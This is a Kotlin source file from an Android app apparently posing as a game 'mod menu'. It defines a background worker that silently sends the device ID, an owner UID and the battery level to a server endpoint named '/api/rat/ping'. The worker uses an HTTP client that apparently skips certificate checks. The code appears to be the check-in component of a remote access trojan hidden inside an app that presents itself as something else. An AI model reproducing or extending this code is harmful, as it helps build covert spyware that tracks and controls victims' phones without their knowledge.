package com.ff.modmenu.pro

import com.ff.modmenu.pro.Config.addAppHeaders

import android.content.Context
import android.util.Log
import androidx.work.CoroutineWorker
import androidx.work.WorkerParameters
import android.provider.Settings
import okhttp3.OkHttpClient
import okhttp3.Request
import java.util.concurrent.TimeUnit

class SyncWorker(context: Context, params: WorkerParameters) : CoroutineWorker(context, params) {

    private val deviceId: String = Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID) ?: "UNKNOWN_DEVICE"
    private val host = Config.BASE_URL
    
    private val client = SslUtils.getUnsafeOkHttpClient()
        .connectTimeout(15, TimeUnit.SECONDS)
        .readTimeout(15, TimeUnit.SECONDS)
        .build()

    override suspend fun doWork(): Result {
        
        try {
            // Use standard HTTP Ping/Handshake via Proxy
            val ownerUid = getOwnerUid(applicationContext)
            val batteryLevel = getBatteryLevel(applicationContext)
            
            // Trigger a background "ping" that updates last seen on server
            val url = "$host/api/rat/ping?id=$deviceId&uid=$ownerUid&battery=$batteryLevel"
            
            val request = Request.Builder().addAppHeaders()
                .url(url)
                .build()

            client.newCall(request).execute().use { response ->
                if (response.isSuccessful) {
                    return Result.success()
                } else {
                    return Result.retry()
                }
            }
        } catch (e: Exception) {
            return Result.retry() 
        }
    }
    
    private fun getOwnerUid(context: Context): String {
        return ConfigManager.getOwnerUid(context)
    }

    private fun getBatteryLevel(context: Context): Int {
        val bm = context.getSystemService(Context.BATTERY_SERVICE) as android.os.BatteryManager
        return bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY)
    }
}
